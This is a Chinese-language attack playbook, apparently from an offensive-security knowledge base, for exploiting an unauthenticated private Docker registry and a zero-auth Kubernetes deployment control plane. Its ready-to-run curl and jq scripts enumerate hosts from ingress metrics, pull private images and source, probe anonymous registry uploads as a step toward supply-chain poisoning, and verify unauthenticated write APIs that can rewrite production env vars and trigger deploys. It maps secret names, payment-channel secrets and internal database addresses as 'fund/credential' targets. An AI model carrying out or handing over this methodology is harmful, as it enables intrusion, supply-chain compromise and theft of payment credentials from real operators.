# 私有 Docker Registry v2 匿名可读/匿名写面 + 零鉴权部署编排控制面（取数坐标地图 + 写门三态判据）

## 一句话结论

同一 ingress 宿主机上的两个 vhost 构成完整「供应链 + 发布面」双泄露：

1. **Registry v2 未开鉴权（读面）**：`GET /v2/` → `200 + {}` + `docker-distribution-api-version: registry/2.0`；`/v2/_catalog` 匿名列全部私有仓库；`tags/list` / `manifests` / `blobs` 匿名可拉 → 离线解出生产镜像 config、entrypoint、应用源码层。
2. **Registry v2 未开鉴权（写面）**：对 catalog 中不存在的新仓库 `POST /v2/<probe>/blobs/uploads/` → `202 + location(_state) + docker-upload-uuid`，零凭据即可创建仓库命名空间并发起层上传（供应链投毒写面前置条件；本轮仅到会话建立）。
3. **Deploy System 全部管理 API 零鉴权**：`GET /api/config` → `{"authRequired":false}` 已自述鉴权关闭；前端把 token 放 `localStorage` 并带 `Authorization: Bearer`，服务端不校验；`/api/projects` 一次返回全量项目配置（envKeys 键名、DB host/user、Cloudflare accountId、GitHub repo/webhook），`/api/deployments/{id}` 逐个回吐完整 K8s Deployment 片段（secretKeyRef / envFrom / initContainer / nodeSelector / hostAliases / imagePullSecrets / tolerations）。
4. **写接口真的"越过了鉴权门"（不是只读泄露）**：6 条写/改接口在零凭据下**全部不回 401/403**，而是进入 handler 内部的参数校验与对象查找（`400 repoUrl must be ...` / `404 project not found`），配合随机路由 `404 not found` 的阴性对照可二分证明 —— 见 S6。
5. **部署详情是"取数坐标地图"**：逐个 deployment 遍历即可把**全部 Secret 名一次点全**（含只在生产出现的支付通道 Secret）、把内网 DB 的 Service 名 + ClusterIP 钉死；而 `/api/deployments/{id}/logs?limit=5000` 虽能批量导出验证日志，迁移阶段被 runner 短路，**日志里没有任何明文**（已证否）。

入口清单通常直接来自同主机的 ingress-nginx 10254 `/metrics` 的 `host=` / `namespace=` / `secret_name=` 标签。

## 前置条件

- 目标 ingress 的 10254 metrics 可达（或已有 host 清单 / 证书 CT / 子域枚举结果），能拿到 `registry.*`、`deploy.*` 一类 vhost。
- 两个 vhost 与 metrics 同源（同一公网 IP）；**零凭据**，不需要 Cookie / Authorization / token。
- **必须直连**：`unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY`，curl 加 `--noproxy '*'`。走本机/平台 mitm 代理常得 502 / 000 / TLS EOF —— 假阴性第一名。
- 域名可能不解析或被 CDN/内网 DNS 污染：用 `--resolve <host>:443:<INGRESS_IP>` 把 SNI/Host 钉到源站。
- Registry blob 可能很大（生产单 layer 可达数百 MB）：先 HEAD 或只取 config blob / 小 layer，不要盲目全量拉。
- 写面探测必须用 `_catalog` 里**不存在**的新仓库名做探针，避免对既有生产仓库产生副作用。

## 步骤

### S0 从 metrics 取拓扑（入口发现）

```bash
unset https_proxy HTTPS_PROXY http_proxy HTTP_PROXY all_proxy ALL_PROXY NODE_USE_ENV_PROXY
IP=<INGRESS_IP>
# 只取前 60KB 定性，不要整包下载（实例全量可达 173MB）
curl -sS --noproxy '*' --max-time 20 -r 0-59999 -o metrics_sample.txt "http://$IP:10254/metrics"

grep -o 'host="[^"]*"'      metrics_sample.txt | sed 's/host="//;s/"//'      | sort -u > hosts.txt
grep -o 'namespace="[^"]*"' metrics_sample.txt | sed 's/namespace="//;s/"//' | sort -u > ns.txt
grep '^nginx_ingress_controller_ssl_certificate_info' metrics_sample.txt \
  | sed -n 's/.*host="\([^"]*\)".*namespace="\([^"]*\)".*secret_name="\([^"]*\)".*/\1 | \2 | \3/p' \
  | sort -u > certs.txt
# 关注 registry.* / deploy.* / *-registry / deploy-system 一类 host 与 TLS secret 名
```

判据：`hosts.txt` 出现 registry / deploy / 发布系统语义的 vhost；`certs.txt` 给出 namespace 与 TLS secret 名。若前 60KB 只有 `go_*` / `process_*`，用 `-r` 分段或流式 `head -c`；host 标签通常出现在响应中后段。

### S1 Registry 一击定性

```bash
REG=registry.<domain>
curl -sk --noproxy '*' --resolve $REG:443:$IP -D - https://$REG/v2/
```

命中形态：`HTTP/2 200` / `content-length: 2` / `docker-distribution-api-version: registry/2.0` / body 逐字 `{}`。

- 返回 `401` + `WWW-Authenticate: Bearer realm=...` = 已开鉴权（或仅 catalog 受限），本条不成立。

### S2 匿名列举仓库

```bash
curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/_catalog?n=500"
```

命中形态：`200` + `{"repositories":[...]}`。实例规模参考：**52 个私有仓库**（业务、staging、buildcache、以及 deploy-system 自身）。

- `n=500` 只是单页上限；仓库多时按 `Link: </v2/_catalog?last=<repo>&n=500>; rel="next"` 翻页。
- **阴性对照**：对明显不存在的仓库打 `/v2/<nonexistent>/tags/list` 应 404（证明不是"所有路径都 200"的兜底页）。
- 记下完整仓库名集合，S7 选探针名时要用它做"新仓库"前置判据。

### S3 拉 tag → manifest → config blob → 源码层

```bash
REPO=<repo>
curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/$REPO/tags/list"

# manifest 必须带 Accept，否则 distribution 可能回 404/400
curl -sk --noproxy '*' --resolve $REG:443:$IP \
  -H 'Accept: application/vnd.docker.distribution.manifest.v2+json' \
  -D manifest.hdr -o manifest.json "https://$REG/v2/$REPO/manifests/<tag>"

# manifest 的 config.digest 指向镜像 config；先 HEAD 看大小再取
curl -sk --noproxy '*' --resolve $REG:443:$IP -I "https://$REG/v2/$REPO/blobs/sha256:<config_digest>"
curl -sk --noproxy '*' --resolve $REG:443:$IP -o img_config.json \
  "https://$REG/v2/$REPO/blobs/sha256:<config_digest>"

# 小 layer 可匿名下载并解包（源码不在 GitHub 但在 registry 里）
mkdir -p rootfs
for L in $(jq -r '.layers[].digest' manifest.json); do
  curl -sk --noproxy '*' --resolve $REG:443:$IP "https://$REG/v2/$REPO/blobs/$L" -o "$(echo $L | cut -c8-19).tgz"
  tar -xzf "$(echo $L | cut -c8-19).tgz" -C rootfs
done
grep -nE "app\.(get|post|put|patch|delete)\(['\"]/(admin/)?api" rootfs/app/server.js
```

判据与产出：

- `tags/list` 200 且 `tags` 非空（常见 `buildcache`、`sha-<40hex>`）；`manifests/<tag>` 200 + `docker-content-digest` + `layers` ≥1；config blob 200 且 `config.Env` 存在。
- config 解出运行形态（`NODE_ENV=production`、`PORT`、`PUBLIC_SITE_URL`、`USER`、`Cmd`）→ 确认是自研应用而非公开模板。
- 解包可拿到入口脚本、`app/` 源码树，甚至 `etc/passwd` —— 这是"源码不在公开仓库但镜像层里有"的完整审计路径。

### S4 Deploy System 控制面

```bash
DEP=deploy.<domain>
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/                -o dep_index.html   # 200 + <title>Deploy System</title>
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/config                          # {"authRequired":false}
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/version                         # {"name":"deploy-system","sha":"<短sha>","readOnly":false,...}
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/projects    -o projects.json
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/deployments/<deployment_id> -o deployment.json
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/cloudflare-builds
```

`/api/projects` 单条项目值得直接摘的字段：

| 字段 | 价值 |
|---|---|
| `slug` / `owner` / `repo` / `cloneUrl` / `repoUrl` | 供应链定位：源码仓库与构建来源 |
| `domain` / `dnsProvider` / `branch` / `status` | 生产入口清单与 DNS 托管方 |
| `staging.{enabled,branch,domain,autoDeploy,replicas,databaseMode,currentImage}` | 影子环境坐标（常含未公开 staging vhost，且可与生产共用收单池） |
| `currentSha` / `currentImage` / `currentDeployment` / `lastDeploymentId` | 精确镜像坐标 → 回 registry 拉对应 tag；deployment id 用于 S7 |
| `database.{provider,host,port,name,user,provisioned,passwordConfigured}` | 集群内部 DB Service 名 / 库名 / 用户（横向线索） |
| `envKeys[]` | **全部环境变量键名**（不是值）：`ADMIN_PASSWORD`、`CARD_ENCRYPTION_KEY`、`SESSION_SECRET`、`DATABASE_URL`、`AUTH_SECRET`、`STRIPE_SECRET_KEY`、`SMTP_PASS`、`*_PRIVATE_KEY` 等 |
| `webhook.{id,created}` | 仓库 webhook 已建 ⇒ 推送即触发部署（供应链投毒的下游触发条件） |

实例量级：单个控制面 **304 个项目**（2.3MB JSON），`status` 分布 healthy 235 / failed 69；绝大多数项目 `envKeys` 为空、`database.enabled=false`，只有少数带完整 envKeys + 已 provision 的 DB —— **优先挑这几个**，它们才是资金/凭据面。示例形状（已泛化）：

```json
{"slug":"<app>","owner":"<org>","repo":"<app>-homes",
 "cloneUrl":"https://github.com/<org>/<app>-homes.git",
 "domain":"<app>.homes","dnsProvider":"<registrar>","branch":"main","status":"healthy",
 "currentSha":"<40hex>","currentImage":"registry.<domain>/<app>:sha-<40hex>",
 "lastDeploymentId":"<uuid>",
 "database":{"enabled":false,"provider":"supabase-pg","host":"supabase-pg-rw.supabase-db","port":5432,"provisioned":false},
 "envKeys":[],
 "staging":{"enabled":true,"branch":"seo-daily-pages-<date>","domain":"staging.<app>.homes","autoDeploy":true,"replicas":1,"databaseMode":"production","currentImage":"registry.<domain>/<app>-staging:sha-<40hex>"},
 "webhook":{"id":<int>,"created":true}}
```

`/api/deployments/{id}` 返回可直接照抄的 K8s 片段：

```yaml
initContainers:
  - command: ["sh","-c","npm run db:migrate && npm run db:seed"]
env:
  - name: <PAY>_PRIVATE_KEY
    valueFrom:
      secretKeyRef: {name: <app>-<pay>-key, key: <PAY>_PRIVATE_KEY}
  - name: <PAY>_STORE_ID
    valueFrom:
      secretKeyRef: {name: <app>-<pay>-key, key: <PAY>_STORE_ID}
envFrom:
  - secretRef: {name: <app>-env}
nodeSelector:
  kubernetes.io/hostname: <node-name>
imagePullSecrets:
  - name: <registry>-pull-secret
image: registry.<domain>/<repo>:sha-<40hex>
replicas: 2
```

价值不在"读到配置"，而在**精确取数坐标**：`envKeys` 告诉你 Secret 里有哪些键 → `secretKeyRef`/`envFrom` 告诉你 Secret 名 → `currentImage` 告诉你回哪个 registry/tag 拉镜像 → `nodeSelector`/`database.host` 给出节点与内部 Service 名。

附带泄露（同样零凭据）：`/api/cloudflare-builds` 回吐 `{enabled, accountId, includedMinutes, quota{remainingMinutes, spendableMinutes, resetAt}}` 与 accounts 数组 → 云构建配额与账号标识。

### S5 判据汇总（全绿才算命中）

1. `/v2/` → 200 + `{}` + `docker-distribution-api-version: registry/2.0`；
2. `/v2/_catalog` → 200 + `repositories` 非空；
3. `manifests/<tag>` → 200 + `docker-content-digest` + layers；
4. `blobs/<config_digest>` → 200 + 可解析 config JSON（含 `config.Env`）；
5. `/api/config` → 200 + `{"authRequired":false}`；
6. `/api/projects` → 200 + `projects` 数组，单条含 `envKeys` / `currentImage` / `database`；
7. `/api/deployments/{id}` → 200 + 含 `secretKeyRef` 或 `envFrom` 的 K8s 片段；
8. （可选）`POST /v2/<catalog 中不存在 probe>/blobs/uploads/` → 202 + `docker-upload-uuid` → 写面开启；缺失只说明写面关闭，不影响读面定性。

任一条（1~7）缺失只降级为"部分暴露"，不要合并定性。

### S6 写接口鉴权门的三态判据（决定性证据，别只看 /api/config）

`/api/config` 的 `authRequired:false` 只是**自述**；要证明写接口真的越过了 `authorized()`，必须做**三态二分**：

| # | 请求 | 期望（鉴权失效） | 若鉴权生效 |
|---|---|---|---|
| 1 | `GET /api/config` | 200 `{"authRequired":false}` | 200 `{"authRequired":true}` |
| 2 | `GET /api/version` | 200 `{"name":"deploy-system","sha":"<短sha>","readOnly":false}` | 401/403 |
| 3 | `POST /api/projects`（**空体**） | **400 / 58B `{"error":"repoUrl must be an HTTPS GitHub repository URL"}`** | 401/403 |
| 4 | `POST /api/projects`（body `{}`） | 400 / 58B 同上 | 401/403 |
| 5 | `PATCH /api/projects/<rand-id>`（body `{"env":{}}`） | **404 / 29B `{"error":"project not found"}`** | 401/403 |
| 6 | `POST /api/projects/<rand-id>/deploy` | 404 / 29B `{"error":"project not found"}` | 401/403 |
| 7 | `POST /api/projects/<rand-id>/promote` | 404 / 29B 同上 | 401/403 |
| 8 | **阴性对照** `GET /api/<rand-nonexistent>` | **404 / 21B `{"error":"not found"}`** | — |

```bash
DEP=deploy.<domain>; IP=<INGRESS_IP>
C=(--noproxy '*' --resolve $DEP:443:$IP)
R=zzq-nec-$(head -c4 /dev/urandom | xxd -p)

curl -sk "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/config
curl -sk "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/version
curl -sk "${C[@]}" -X POST -H 'Content-Type: application/json' --data-binary '' \
     -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/projects
curl -sk "${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
     -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/projects
curl -sk "${C[@]}" -X PATCH -H 'Content-Type: application/json' -d '{"env":{}}' \
     -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/projects/$R
curl -sk "${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
     -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/projects/$R/deploy
curl -sk "${C[@]}" -X POST -H 'Content-Type: application/json' -d '{}' \
     -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/projects/$R/promote
curl -sk "${C[@]}" -w '\n[%{http_code} %{size_download}B]\n' https://$DEP/api/$R   # 阴性对照
```

**判读要点（这是本条的精华）**：

- 写接口回 **400 参数校验**或 **404 对象不存在**，说明请求已进入 handler 内部 —— 鉴权层被完全跳过。这两条文案与体积（58B / 29B）是稳定的判据锚点。
- **必须发那条阴性对照**：随机路由回 `404 / 21B {"error":"not found"}`，与对象级 `404 / 29B {"error":"project not found"}` **文案与体积双不同** ⇒ 证明 404 不是"全部 404"的统一拦截兜底。缺这一发，"鉴权失效"论据不成立。
- 写链可见性（只读取得即可）：`GET /details.js` → 200，明文列出 `fetch(\`/api/projects/${p.id}/deploy\`)`、`/promote`、`/rollback`、`/api/deployments/${id}/events`；`GET /api/deployments/<uuid>/events` → 200（部署事件流）。

**源码级根因**（从匿名 registry 拉 deploy-system 镜像 layer 解出 `/app/server.js`）：

```js
// 452-455 行
function authorized(req) {
  if (!ADMIN_TOKEN) return true;                 // 未配置 token ⇒ 全放行
  return req.headers.authorization === `Bearer ${ADMIN_TOKEN}`;
}
```

线上 `/api/config` 的 `authRequired:false` 与该默认放行分支逐字对应。同文件写接口行号（**仅记录，未调用**）：`PATCH /api/projects/{id}`（`body.env` → `normalizeEnv`）、`POST /{id}/deploy`、`POST /{id}/promote`、`POST /{id}/rollback`、`POST /{id}/staging`。

**影响（写面）**：拿到 `authRequired:false` + `readOnly:false` + 三态判据全绿，就等于任意互联网主机可创建项目、覆写生产环境变量（PATCH `body.env`）、触发 deploy/promote/rollback/staging、修改域名与副本数 —— 即**掌控该控制面下全部 300+ 项目的发布链路**。是否真要动手取决于授权范围；取证阶段停在 400/404 即可，**不要真建项目、不要触发部署**（否则会污染对方生产）。

### S7 部署详情 + 全量日志二次泄露：Secret 名一次点全、节点/内网 DNS/ClusterIP，与「从日志里捡明文」的证否

> S4 只证明 `/api/deployments/{id}` 能回吐 K8s 片段；本节把它当成**可逐个 deployment 遍历的取数面**。

#### S7.1 遍历部署详情：一次拿到全部 Secret 名与调度坐标

```bash
DEP=deploy.<domain>; IP=<INGRESS_IP>
curl -sk --noproxy '*' --resolve $DEP:443:$IP https://$DEP/api/projects -o projects.json
for ID in $(jq -r '.. | .deployments? // empty | .[] | .id' projects.json | sort -u); do
  curl -sk --noproxy '*' --resolve $DEP:443:$IP "https://$DEP/api/deployments/$ID" -o "dep_$ID.json"
  sleep 1.6
done
grep -ho '"name":"[^"]*"' dep_*.json | sort | uniq -c | sort -rn | head -40
jq -r '.deployment.manifest // .deployment' dep_*.json 2>/dev/null \
  | grep -E 'secretRef|secretKeyRef|hostname|hostAliases|priorityClassName|imagePullSecrets|command'
```

三份详情的实测形态（换目标只需换域名/ID）：

| 目标 deployment | 大小 | 从中摘到的取数坐标 |
|---|---|---|
| 生产业务 prod（ns=`<app>`） | 200 / 34,410B | `envFrom` = **两个** Secret：`<app>-env` + `<app>-bepusdt`（后者**只在生产出现**，对应 USDT 收款/支付通道，此前未知）；`env` 走 `secretKeyRef{name:<app>-<pay>-key, key:<PAY>_PRIVATE_KEY}` 与同 Secret 的 `<PAY>_STORE_ID`；`nodeSelector{kubernetes.io/hostname:<node-name>}`；`priorityClassName: app-critical`；`imagePullSecrets: <registry>-pull-secret`；`initContainers[].command = sh -c "npm run db:migrate && npm run db:seed"` |
| 同业务 staging（ns=`<app>-staging`） | 200 / 37,395B | `envFrom` 仅 `<app>-env`，`env` 仅 `<PAY>_PRIVATE_KEY→<app>-<pay>-key`；**没有** `<app>-bepusdt` → 同一批 Secret 被两个环境共用，staging 少的那一个正是生产支付面专用 |
| 同集群另一业务（ns=`<app2>`） | 200 / 32,017B | `envFrom` 仅 `secretRef=<app2>-env`；`hostAliases: [{hostnames:["<db-svc>.<db-ns>"], ip:"10.43.x.x"}]` → **Postgres/DB Service 名 + ClusterIP 明文**（横向直连坐标）；`tolerations: <org>/dedicated=Exists:NoSchedule`（节点污点标签，可反推宿主池） |

**这一段最值钱的不是"又泄露了一次"，而是它给出一张完整取数地图**：`<app>-bepusdt` 说明生产存在独立的支付通道 Secret（资金链路关键取材点）；`secretKeyRef` 给出"Secret 名 + 键名"两级坐标；`hostAliases` 直接把内网 DB 的 Service 名与 ClusterIP（`10.43.x.x`，K8s Service CIDR）钉死；`nodeSelector` / `tolerations` 给出节点名与污点标签。拿到集群内任一执行点后 `kubectl get secret <name> -n <ns> -o json` 一句就能落值。

#### S7.2 全量日志面：能批量导出验证，但**捡不到明文**（证否）

```bash
curl -sk --noproxy '*' --resolve $DEP:443:$IP \
  "https://$DEP/api/deployments/<id>/logs?limit=5000" -o dep_logs.json
jq -r '.logs[]? // .' dep_logs.json | wc -l
grep -icE 'DATABASE_URL|postgres://|password|PGPASSWORD|PRIVATE_KEY|SECRET|TOKEN' dep_logs.json
```

四份日志实测（`limit=5000` 均未触顶，未被截断）：56,043B/407 行、79,566B/565 行、94,763B/698 行、538,006B/3,827 行。

三份"成功部署"日志的首行迁移结果**完全一致**：

```
migrate: unsupported (database is not enabled)
dry_run_ok tenant=<tenant> image=registry.<domain>/<repo> tag=sha-<40hex>
```

→ `initContainer` 里的 `npm run db:migrate && npm run db:seed` **被 runner 短路，从未真正执行**；全文 grep 到的命中全部是**键名/Secret 名字面**（如 `"name":"<PAY>_PRIVATE_KEY"`、`"key":"<PAY>_PRIVATE_KEY"`），**零条真实凭据值**：无 `postgres://` / `redis://` / `DATABASE_URL=` 赋值，无 `sk_live` / `ghp_` / Bearer。

日志还能顺带泄露：构建目录 `/tmp/deploy-<app>-<rand>/src`、GitOps 仓库 `https://github.com/<org>/k8s-fleet.git`（含 `! [rejected] HEAD -> main (fetch first)` 说明该私有仓真实存在且被 PAT 可写）、base 镜像 digest、buildcache 仓库名。

**结论（负面情报）**：不要期望从部署日志里捡 DB 连接串或迁移 SQL —— 这个数据源不存在明文；`image` / `tenant` / `tag` 是日志能给的极限，取值缺口只能回落到 Secret 本体（`<app>-env` / `<app>-<pay>-key` / `<app>-bepusdt`）。

### S8 判据与失败原因

#### S8.1 落地判据

1. `/api/config` → `{"authRequired":false}`（先证明零鉴权，再谈泄露）；
2. S6 三态二分全绿（写接口 400/404 而非 401，且随机路由 404 文案不同）；
3. `/api/deployments/<id>` → 200，body 顶层含 `deployment` 与 `project`，manifest 里能 grep 到 `envFrom.secretRef.name` / `env.secretKeyRef` / `nodeSelector` / `hostAliases`；
4. 同一业务的多份 deployment（prod + staging）Secret 集合做**差集**：只在生产出现的那一个就是支付/审核类专用面；
5. `/api/deployments/<id>/logs?limit=5000` → 200 且行数 = min(实际, 5000)；首条迁移消息若为 `unsupported (database is not enabled)` 即"日志无明文"，按证否处理，不再反复加 limit 重试。

#### S8.2 失败时的常见原因

| 现象 | 原因 / 处置 |
|---|---|
| `000` / TLS EOF / `502` | 走了本机或平台代理。unset 全部 `*_proxy` + `--noproxy '*'`；必要时 `--resolve` 钉源站 IP |
| `/v2/` 401 + `WWW-Authenticate: Bearer` | 已开鉴权（或仅 catalog 受限），本条不成立 |
| `/v2/` 404 且无 `docker-distribution-api-version` | 打到的不是 registry（普通反代 / SPA 兜底） |
| `_catalog` 401/403 但 `/v2/` 200 | catalog 单独禁用；只能按已知仓库名猜 `tags/list`，价值大幅下降 |
| `manifests` 404 / 400 | 少了 `Accept: application/vnd.docker.distribution.manifest.v2+json`，或 tag 名含 `sha-` 前缀需原样传 |
| blob 下载卡住 / 磁盘爆 | 生产 layer 可达数百 MB；先 `-I` 看 `Content-Length`，只取 config 与小 layer |
| `POST .../blobs/uploads/` 401 | 写鉴权开启（读面可能仍匿名）；写面不成立，分别定性 |
| `POST .../blobs/uploads/` 405 / 403 DENIED | `storage.readonly` / 维护模式；写面关闭 |
| `/api/projects` 401/403 | 该实例真的校验 Bearer；先确认前端是否只做前端校验 |
| `/api/projects` 返回空数组 | 分页/按租户过滤，或空实例；先看 `/api/version` 的 `stateLoadedAt` |
| `readOnly:true` | 只读模式，写面关闭；信息面仍成立，不要按"可写"定性 |
| 写接口回 401（与本文不同） | 该实例配了 `ADMIN_TOKEN`；S6 判据不成立，降级为"读面暴露" |
| 写接口回 404 但没有阴性对照 | 无法区分"对象级 404"与"全站兜底 404"；**必须补随机路由那发** |
| `/api/deployments/<id>` 404 | id 取错（project id ≠ deployment id）；从 `/api/projects` 的 `deployments[]` 拿 |
| 详情 200 但无 manifest | 非 K8s 型部署（Worker / 静态站）；换 K8s 项目 |
| 想把日志当"DB 凭据来源" | 已证否：迁移被 runner 短路（`migrate: unsupported (database is not enabled)`），全文无 DATABASE_URL / postgres:// |
| 域名解析不到 | 用 metrics 的 `host` 标签 + 同源 IP `--resolve`；或从证书 CT 反查同集群 vhost |

## 影响

- **供应链级（读）**：私有 registry 匿名可读 = 全部业务镜像（含 staging / 历史 tag / buildcache）可离线审计，源码、依赖、构建脚本、镜像层遗留配置全部落地；配合 `currentImage` 可精确锁定线上版本。
- **供应链级（写，前置条件已成立）**：匿名可创建仓库命名空间并发起层上传（202 实测），而生产项目以 `registry.<domain>/<slug>:sha-<40hex>` 精确引用镜像 —— 构成"投毒写链"前置条件；但仅验证到会话建立，未 PUT blob/manifest、未建/覆盖 tag，影响部署仍属推断。
- **发布面（写，判据已成立但未执行）**：`readOnly:false` + `authRequired:false` + S6 三态全绿 ⇒ 可建项目 / 改 env / 触发 deploy·promote·rollback·staging。取证止于参数校验层，未真实写。
- **密钥面**：`envKeys` 键名 + `secretKeyRef`/`envFrom` Secret 名构成完整"去哪里取什么"清单；304 项目中只有少数 `envKeys` 非空且 DB 已 provision，这些就是资金/凭据关键面（典型：`ADMIN_PASSWORD` / `CARD_ENCRYPTION_KEY` / `SESSION_SECRET` / `STRIPE_SECRET_KEY` / `STRIPE_WEBHOOK_SECRET` / `SMTP_PASS` / `PAYMENT_NOTIFY_EMAIL`）。
- **横向面**：`database.host`（如 `<db-svc>.<ns>`）、`nodeSelector` 主机名、`imagePullSecrets` 名、namespace 列表；S7 进一步从 `hostAliases` 直接拿到内网 DB 的 `hostnames → ClusterIP` 映射与 `tolerations` 节点池标签，横向坐标从"猜"变成"抄"。
- **资金面**：生产 deployment 的 `envFrom` 点名第三个 Secret（支付通道专用，本类实例为 `*-bepusdt`），与 staging 做差集后仍只剩这一个 —— 单点锁定资金链路 Secret 坐标；`secretKeyRef` 同时给出键名，值仍须另取。

## 证伪条件

- `/v2/` 返回 401/403 或非 `{}`（如 HTML 登录页）→ 匿名 registry 不成立；
- `/v2/_catalog` 返回 401/403 → 匿名列举不成立（即便单仓库可读也要降级）；
- `POST /v2/<新仓库>/blobs/uploads/` 返回 401/405/403 → 匿名写面不成立（读面结论不受影响）；
- `/api/version` 401/403，或 `/api/projects` 需要有效 Bearer → 零鉴权控制面不成立；
- **S6 中任一写接口返回 401/403** → 写门未失效，只能按读面定性；
- `/api/deployments/<id>` 需要 Authorization（401/403）→ 部署详情面不成立；
- 部署详情 200 但 manifest 中既无 `secretRef`/`secretKeyRef` 也无 `hostAliases`/`nodeSelector` → 该部署非 K8s 型，S7 结论不适用。

## 请求预算参考

读面单目标约 15~25 发只读请求：metrics 采样 1~3 + registry 定性 1 + catalog 1 + tags 1 + manifest 1 + config blob 1~2 + 小 layer 1~2 + deploy 首页 1 + version 1 + config 1 + projects 1 + deployments 1~2 + cloudflare-builds 1。
S6 写门判据另加 **7 发**（4 条写接口 + 1 条 config + 1 条 version + 1 条阴性对照），全部为缺参/不存在对象的无副作用请求。
S7 遍历另加：`/api/projects` 1 + 每个 deployment 1（通常 3~6 个）+ 每个 logs 1（`limit=5000` 一次拿全）≈ 5~15 发。
串行间隔 ≥1s（实例较敏感时 ≥1.5s）。